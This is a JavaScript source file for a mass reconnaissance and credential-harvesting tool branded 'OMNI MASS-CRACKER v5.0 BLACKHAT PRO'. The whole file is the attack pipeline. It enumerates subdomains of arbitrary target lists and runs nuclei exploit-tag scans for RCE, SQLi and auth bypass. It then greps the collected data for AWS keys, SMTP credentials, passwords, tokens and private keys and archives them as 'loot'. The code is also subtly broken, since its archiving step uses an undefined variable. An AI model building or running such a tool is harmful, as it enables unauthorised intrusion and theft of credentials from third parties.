const fs = require('fs');
const path = require('path');
const { spawn } = require('child_process');
const crypto = require('crypto');

class MassCracker {
  constructor(outputDir = './output/masscrack') {
    this.outputDir = outputDir;
    this.workDir = outputDir;
    if (!fs.existsSync(outputDir)) fs.mkdirSync(outputDir, { recursive: true });
    this.jobs = new Map();
    this.PENTEST_DIR = '/home/mass/pentest';
    this.RESOLVERS = `${this.PENTEST_DIR}/resolvers.txt`;
    this.TOOLS = {
      subfinder: '/home/mass/go/bin/subfinder',
      httpx: '/home/mass/go/bin/httpx',
      nuclei: '/home/mass/go/bin/nuclei',
      katana: '/home/mass/go/bin/katana',
      gau: '/home/mass/go/bin/gau',
      massdns: '/usr/local/bin/massdns',
      trufflehog: '/home/mass/.local/bin/trufflehog',
      gobuster: '/home/mass/go/bin/gobuster'
    };
  }

  generateJobId() {
    return 'mc_' + crypto.randomBytes(4).toString('hex') + '_' + Date.now();
  }

  spawnCmd(cmd, timeoutMin = 60, onData) {
    return new Promise((resolve) => {
      const proc = spawn(cmd, { shell: true, stdio: ['ignore', 'pipe', 'pipe'] });
      let killed = false;
      let stdout = '', stderr = '';

      const timer = setTimeout(() => {
        killed = true;
        proc.kill('SIGKILL');
        resolve({ code: 1, stdout, stderr, killed: true });
      }, timeoutMin * 60 * 1000);

      proc.stdout.on('data', d => {
        const chunk = d.toString();
        stdout += chunk;
        if (onData) onData(chunk);
      });
      proc.stderr.on('data', d => { stderr += d.toString(); });
      proc.on('close', code => {
        if (!killed) clearTimeout(timer);
        resolve({ code: code || 0, stdout, stderr, killed: false });
      });
      proc.on('error', err => {
        clearTimeout(timer);
        resolve({ code: 1, stdout, stderr, error: err.message });
      });
    });
  }

  async countLines(file) {
    try {
      const data = fs.readFileSync(file, 'utf8');
      return data.split('\n').filter(l => l.trim()).length;
    } catch { return 0; }
  }

  async touchFile(file) {
    try {
      fs.accessSync(file);
    } catch {
      fs.writeFileSync(file, '');
    }
  }

  async startJob(targetsFile, options = {}) {
    const jobId = this.generateJobId();
    const W = path.join(this.workDir, jobId);
    fs.mkdirSync(W, { recursive: true });

    const job = {
      id: jobId,
      status: 'running',
      startTime: Date.now(),
      workDir: W,
      phases: [],
      logs: [],
      results: {},
      options: {
        subfinderThreads: options.subfinderThreads || 250,
        httpxThreads: options.httpxThreads || 400,
        httpxRate: options.httpxRate || 1000,
        nucleiConcurrency: options.nucleiConcurrency || 150,
        nucleiBulk: options.nucleiBulk || 100,
        katanaConcurrency: options.katanaConcurrency || 50,
        katanaDepth: options.katanaDepth || 3,
        massdnsHashmap: options.massdnsHashmap || 50000,
        gauThreads: options.gauThreads || 50,
        enableAws: options.enableAws !== false,
        enableSmtp: options.enableSmtp !== false,
        enableSecrets: options.enableSecrets !== false,
        enableNuclei: options.enableNuclei !== false,
        ...options
      }
    };
    this.jobs.set(jobId, job);

    // Démarrer le pipeline en arrière-plan
    this._runPipeline(job, targetsFile).catch(err => {
      job.status = 'error';
      job.error = err.message;
      job.endTime = Date.now();
    });

    return { jobId, status: 'started', workDir: W };
  }

  async _runPipeline(job, targetsFile) {
    const W = job.workDir;
    const opts = job.options;
    const log = (msg) => {
      job.logs.push({ time: Date.now(), msg });
      if (job.logs.length > 5000) job.logs = job.logs.slice(-5000);
    };

    try {
      // Phase 0: Setup
      log('PHASE 0: Loading targets...');
      const targetFile = path.join(W, 'targets.txt');
      fs.copyFileSync(targetsFile, targetFile);
      await this.spawnCmd(`sed -i '/^$/d; s/[[:space:]]//g' "${targetFile}"`);
      await this.spawnCmd(`sort -u "${targetFile}" -o "${targetFile}"`);
      const totalTargets = await this.countLines(targetFile);
      job.results.totalTargets = totalTargets;
      log(`Loaded ${totalTargets} targets`);

      if (totalTargets === 0) {
        job.status = 'completed';
        job.endTime = Date.now();
        return;
      }

      // Phase 1: Mass Recon
      log('PHASE 1: Mass Recon (subfinder + massdns + gau)...');
      await this.touchFile(`${W}/massdns_raw.txt`);
      await this.touchFile(`${W}/subs.txt`);
      await this.touchFile(`${W}/gau_urls.txt`);

      await Promise.all([
        this.spawnCmd(`"${this.TOOLS.massdns}" -r "${this.RESOLVERS}" -t A -o S -s ${opts.massdnsHashmap} -w "${W}/massdns_raw.txt" "${targetFile}"`, 30),
        this.spawnCmd(`"${this.TOOLS.subfinder}" -dL "${targetFile}" -t ${opts.subfinderThreads} -all -silent -o "${W}/subs.txt"`, 30),
        this.spawnCmd(`cat "${targetFile}" | "${this.TOOLS.gau}" --threads ${opts.gauThreads} --subs --o "${W}/gau_urls.txt"`, 30)
      ]);

      await this.spawnCmd(`cat "${W}/subs.txt" "${W}/massdns_raw.txt" | grep -oP '[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}' | sort -u > "${W}/all_subs.txt"`);
      const totalSubs = await this.countLines(`${W}/all_subs.txt`);
      job.results.totalSubs = totalSubs;
      log(`Found ${totalSubs} unique subdomains`);

      // Phase 2: HTTPX Probe
      log('PHASE 2: HTTPX Mass Probe...');
      await this.spawnCmd(`"${this.TOOLS.httpx}" -l "${W}/all_subs.txt" -t ${opts.httpxThreads} -rl ${opts.httpxRate} -silent -td -sc -title -o "${W}/live_full.txt"`, 20);
      await this.spawnCmd(`"${this.TOOLS.httpx}" -l "${W}/all_subs.txt" -t ${opts.httpxThreads} -rl ${opts.httpxRate} -silent -o "${W}/live.txt"`, 20);
      const liveCount = await this.countLines(`${W}/live.txt`);
      job.results.liveCount = liveCount;
      log(`Found ${liveCount} live hosts`);

      if (liveCount === 0) {
        job.status = 'completed';
        job.endTime = Date.now();
        return;
      }

      // Phase 3: Deep Crawling
      log('PHASE 3: Deep Crawling (katana + gau)...');
      await this.touchFile(`${W}/katana_out.txt`);
      await this.touchFile(`${W}/sensitive_urls.txt`);

      await Promise.all([
        this.spawnCmd(`"${this.TOOLS.katana}" -l "${W}/live.txt" -d ${opts.katanaDepth} -jc -kf all -c ${opts.katanaConcurrency} -silent -o "${W}/katana_out.txt"`, 30),
        this.spawnCmd(`grep -Ei "\\.env|\\.bak|\\.zip|\\.git|config\\.|admin|login|backup|secret|api|token|\\.sql|\\.log|\\.xml" "${W}/gau_urls.txt" > "${W}/sensitive_urls.txt"`, 10)
      ]);

      await this.spawnCmd(`cat "${W}/katana_out.txt" "${W}/sensitive_urls.txt" "${W}/gau_urls.txt" | sort -u > "${W}/all_endpoints.txt"`);
      job.results.endpoints = await this.countLines(`${W}/all_endpoints.txt`);
      job.results.sensitiveUrls = await this.countLines(`${W}/sensitive_urls.txt`);
      log(`Crawled ${job.results.endpoints} endpoints, ${job.results.sensitiveUrls} sensitive URLs`);

      // Phase 4: Nuclei Scan
      if (opts.enableNuclei) {
        log('PHASE 4: Nuclei Mega-Scan...');
        await this.touchFile(`${W}/vulns_critical.txt`);
        await this.touchFile(`${W}/vulns_exploit.txt`);

        await Promise.all([
          this.spawnCmd(`"${this.TOOLS.nuclei}" -l "${W}/live.txt" -severity critical,high -c ${opts.nucleiConcurrency} -bs ${opts.nucleiBulk} -o "${W}/vulns_critical.txt"`, 45),
          this.spawnCmd(`"${this.TOOLS.nuclei}" -l "${W}/live.txt" -tags rce,lfi,ssti,sqli,xss,ssrf,idor,auth-bypass -c ${opts.nucleiConcurrency} -o "${W}/vulns_exploit.txt"`, 45)
        ]);

        await this.spawnCmd(`cat "${W}/vulns_critical.txt" "${W}/vulns_exploit.txt" | sort -u > "${W}/all_vulns.txt"`);
        job.results.vulns = await this.countLines(`${W}/all_vulns.txt`);
        job.results.criticalVulns = await this.countLines(`${W}/vulns_critical.txt`);
        log(`Found ${job.results.vulns} vulns (${job.results.criticalVulns} critical/high)`);
      }

      // Phase 5: AWS / Cloud / Secrets Hunting
      if (opts.enableAws || opts.enableSecrets) {
        log('PHASE 5: Cloud & Secret Hunting...');
        await this.touchFile(`${W}/aws_keys.txt`);
        await this.touchFile(`${W}/trufflehog_results.txt`);
        await this.touchFile(`${W}/s3_buckets.txt`);
        await this.touchFile(`${W}/smtp_creds.txt`);

        const hunts = [];
        if (opts.enableAws) {
          hunts.push(this.spawnCmd(`grep -rEi "AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|aws_secret_access_key|aws_access_key|aws_session_token" "${W}" > "${W}/aws_keys.txt"`, 15));
          hunts.push(this.spawnCmd(`grep -rEi "s3://|s3\\.amazonaws\\.com|storage\\.googleapis\\.com|blob\\.core\\.windows\\.net" "${W}" > "${W}/s3_buckets.txt"`, 15));
        }
        if (opts.enableSecrets) {
          hunts.push(this.spawnCmd(`"${this.TOOLS.trufflehog}" filesystem "${W}" --json > "${W}/trufflehog_results.txt" 2>/dev/null`, 30));
        }
        if (opts.enableSmtp) {
          hunts.push(this.spawnCmd(`grep -rEi "smtp_host|smtp_port|smtp_user|smtp_pass|smtp_password|mail_host|mail_port|mail_user|mail_pass|email_host|email_port|email_user|email_pass|sendgrid|mailgun|postmark|sparkpost|SES" "${W}" > "${W}/smtp_creds.txt"`, 15));
          hunts.push(this.spawnCmd(`grep -rEi "MAIL_USERNAME|MAIL_PASSWORD|SMTP_USERNAME|SMTP_PASSWORD|EMAIL_HOST_USER|EMAIL_HOST_PASSWORD" "${W}" >> "${W}/smtp_creds.txt"`, 10));
        }
        await Promise.all(hunts);

        job.results.awsKeys = await this.countLines(`${W}/aws_keys.txt`);
        job.results.trufflehog = await this.countLines(`${W}/trufflehog_results.txt`);
        job.results.s3Buckets = await this.countLines(`${W}/s3_buckets.txt`);
        job.results.smtpCreds = await this.countLines(`${W}/smtp_creds.txt`);
        log(`Found ${job.results.awsKeys} AWS keys, ${job.results.s3Buckets} buckets, ${job.results.smtpCreds} SMTP creds, ${job.results.trufflehog} secrets`);
      }

      // Phase 6: Mega Loot Extraction
      log('PHASE 6: Mega Loot Extraction...');
      await this.touchFile(`${W}/loot_passwords.txt`);
      await this.touchFile(`${W}/loot_tokens.txt`);
      await this.touchFile(`${W}/loot_emails.txt`);
      await this.touchFile(`${W}/loot_ips.txt`);
      await this.touchFile(`${W}/loot_private_keys.txt`);
      await this.touchFile(`${W}/loot_db_creds.txt`);

      await Promise.all([
        this.spawnCmd(`grep -rEi "password|passwd|pwd|pass=|mot_de_passe|mdp" "${W}" > "${W}/loot_passwords.txt"`, 10),
        this.spawnCmd(`grep -rEi "api_key|apikey|token|bearer|authorization|secret_key|private_key|access_token|refresh_token|jwt" "${W}" > "${W}/loot_tokens.txt"`, 10),
        this.spawnCmd(`grep -rEohi "[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}" "${W}" | sort -u > "${W}/loot_emails.txt"`, 10),
        this.spawnCmd(`grep -rEoh "([0-9]{1,3}\\.){3}[0-9]{1,3}" "${W}" | sort -u > "${W}/loot_ips.txt"`, 10),
        this.spawnCmd(`grep -rEi "BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY|BEGIN PGP PRIVATE KEY" "${W}" > "${W}/loot_private_keys.txt"`, 10),
        this.spawnCmd(`grep -rEi "database|db_host|db_user|db_pass|db_name|mongodb|mysql|postgres|redis|elasticsearch" "${W}" > "${W}/loot_db_creds.txt"`, 10)
      ]);

      job.results.passwords = await this.countLines(`${W}/loot_passwords.txt`);
      job.results.tokens = await this.countLines(`${W}/loot_tokens.txt`);
      job.results.emails = await this.countLines(`${W}/loot_emails.txt`);
      job.results.ips = await this.countLines(`${W}/loot_ips.txt`);
      job.results.privateKeys = await this.countLines(`${W}/loot_private_keys.txt`);
      job.results.dbCreds = await this.countLines(`${W}/loot_db_creds.txt`);
      log(`Extracted ${job.results.passwords} passwords, ${job.results.tokens} tokens, ${job.results.emails} emails`);

      // Phase 7: Generate Report
      log('PHASE 7: Generating report...');
      const report = this._generateReport(job);
      fs.writeFileSync(path.join(W, 'REPORT.txt'), report);
      fs.writeFileSync(path.join(W, 'results.json'), JSON.stringify(job.results, null, 2));

      // Phase 8: Compress
      log('PHASE 8: Compressing loot...');
      const archiveName = `${jobId}.tar.gz`;
      const archivePath = path.join(this.outputDir, archiveName);
      await this.spawnCmd(`tar -czf "${archivePath}" -C "${this.outputDir}" "${jobId}"`, 10);
      job.results.archive = archivePath;
      job.results.archiveSize = fs.statSync(archivePath).size;
      log(`Archive created: ${archivePath}`);

      job.status = 'completed';
      job.endTime = Date.now();
      log('PIPELINE COMPLETE');

    } catch (err) {
      job.status = 'error';
      job.error = err.message;
      job.endTime = Date.now();
      log('ERROR: ' + err.message);
    }
  }

  _generateReport(job) {
    const r = job.results;
    const elapsed = job.endTime ? Math.floor((job.endTime - job.startTime) / 1000) : 0;
    const timeStr = elapsed > 60 ? `${Math.floor(elapsed / 60)}m${elapsed % 60}s` : `${elapsed}s`;

    return [
      '╔══════════════════════════════════════════════════╗',
      '║  ☢️  OMNI MASS-CRACK INTELLIGENCE REPORT         ║',
      '╚══════════════════════════════════════════════════╝',
      '',
      `📅 Date: ${new Date().toISOString()}`,
      `⏱️  Total Time: ${timeStr}`,
      `📂 Work Dir: ${job.workDir}`,
      `🆔 Job ID: ${job.id}`,
      '',
      '═══ RECONNAISSANCE ═══',
      `🎯 Targets loaded: ${r.totalTargets || 0}`,
      `📡 Subdomains found: ${r.totalSubs || 0}`,
      `🟢 Live hosts: ${r.liveCount || 0}`,
      `🔗 Endpoints crawled: ${r.endpoints || 0}`,
      `🔑 Sensitive URLs: ${r.sensitiveUrls || 0}`,
      '',
      '═══ VULNERABILITIES ═══',
      `🚨 Total vulns: ${r.vulns || 0}`,
      `🔴 Critical/High: ${r.criticalVulns || 0}`,
      '',
      '═══ CLOUD & SECRETS ═══',
      `🔑 AWS keys: ${r.awsKeys || 0}`,
      `🐷 TruffleHog secrets: ${r.trufflehog || 0}`,
      `🪣 Cloud buckets: ${r.s3Buckets || 0}`,
      `📧 SMTP credentials: ${r.smtpCreds || 0}`,
      '',
      '═══ LOOT ═══',
      `🔐 Passwords: ${r.passwords || 0}`,
      `🎫 Tokens/APIs: ${r.tokens || 0}`,
      `📧 Emails: ${r.emails || 0}`,
      `🌐 IPs: ${r.ips || 0}`,
      `🔒 Private Keys: ${r.privateKeys || 0}`,
      `🗄️  DB Credentials: ${r.dbCreds || 0}`,
      '',
      '═══ ARCHIVE ═══',
      `📦 Archive: ${r.archive || 'N/A'}`,
      `📏 Size: ${r.archiveSize ? (r.archiveSize / 1024 / 1024).toFixed(2) + ' MB' : 'N/A'}`,
      '',
      '☢️  OMNI MASS-CRACKER v5.0 BLACKHAT PRO',
    ].join('\n');
  }

  getJob(jobId) {
    return this.jobs.get(jobId) || null;
  }

  getJobResults(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return null;
    return {
      id: job.id,
      status: job.status,
      startTime: job.startTime,
      endTime: job.endTime,
      results: job.results,
      error: job.error,
      elapsed: job.endTime ? job.endTime - job.startTime : Date.now() - job.startTime
    };
  }

  getJobLogs(jobId, limit = 100) {
    const job = this.jobs.get(jobId);
    if (!job) return [];
    return job.logs.slice(-limit);
  }

  listJobs() {
    return Array.from(this.jobs.values()).map(j => ({
      id: j.id,
      status: j.status,
      startTime: j.startTime,
      endTime: j.endTime,
      totalTargets: j.results.totalTargets,
      liveCount: j.results.liveCount,
      awsKeys: j.results.awsKeys,
      smtpCreds: j.results.smtpCreds,
      elapsed: j.endTime ? j.endTime - j.startTime : Date.now() - j.startTime
    }));
  }

  getLootFiles(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return [];
    const W = job.workDir;
    const files = [
      { name: 'aws_keys.txt', path: path.join(W, 'aws_keys.txt'), type: 'aws' },
      { name: 'smtp_creds.txt', path: path.join(W, 'smtp_creds.txt'), type: 'smtp' },
      { name: 'trufflehog_results.txt', path: path.join(W, 'trufflehog_results.txt'), type: 'secrets' },
      { name: 's3_buckets.txt', path: path.join(W, 's3_buckets.txt'), type: 'cloud' },
      { name: 'loot_passwords.txt', path: path.join(W, 'loot_passwords.txt'), type: 'passwords' },
      { name: 'loot_tokens.txt', path: path.join(W, 'loot_tokens.txt'), type: 'tokens' },
      { name: 'loot_emails.txt', path: path.join(W, 'loot_emails.txt'), type: 'emails' },
      { name: 'loot_private_keys.txt', path: path.join(W, 'loot_private_keys.txt'), type: 'keys' },
      { name: 'loot_db_creds.txt', path: path.join(W, 'loot_db_creds.txt'), type: 'database' },
      { name: 'all_vulns.txt', path: path.join(W, 'all_vulns.txt'), type: 'vulns' },
      { name: 'REPORT.txt', path: path.join(W, 'REPORT.txt'), type: 'report' },
      { name: 'results.json', path: path.join(W, 'results.json'), type: 'json' }
    ];
    return files.filter(f => fs.existsSync(f.path)).map(f => ({
      ...f,
      size: fs.statSync(f.path).size,
      lineCount: this._quickCount(f.path)
    }));
  }

  _quickCount(file) {
    try {
      const data = fs.readFileSync(file, 'utf8');
      return data.split('\n').filter(l => l.trim()).length;
    } catch { return 0; }
  }
}

module.exports = MassCracker;

